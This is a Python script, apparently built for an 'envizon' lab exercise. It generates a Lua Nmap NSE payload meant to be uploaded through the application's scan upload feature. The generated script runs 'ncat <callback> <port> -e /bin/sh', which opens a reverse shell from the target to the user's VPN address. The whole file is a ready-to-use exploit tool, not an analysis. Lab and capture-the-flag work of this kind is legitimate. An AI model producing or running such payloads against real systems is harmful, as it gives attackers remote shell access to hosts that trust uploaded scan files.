#!/usr/bin/env python3
"""Create a Lua NSE payload for the envizon lab's scan upload."""

import argparse
import ipaddress
from pathlib import Path


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("callback", help="local VPN IPv4 address")
    parser.add_argument("--port", type=int, default=4444)
    parser.add_argument("--output", type=Path, default=Path("envizon_scan.xml"))
    args = parser.parse_args()

    callback = str(ipaddress.IPv4Address(args.callback))
    if not 1 <= args.port <= 65535:
        parser.error("--port must be between 1 and 65535")

    lua = f'''description = [[Temporary envizon laboratory check.]]
author = "Lab participant"
license = "Same as Nmap"
categories = {{"intrusive"}}

hostrule = function(host)
  return true
end

action = function(host)
  os.execute("ncat {callback} {args.port} -e /bin/sh")
  return "scan complete"
end
'''
    args.output.write_text(lua, encoding="utf-8")
    print(f"Created {args.output}")


if __name__ == "__main__":
    main()
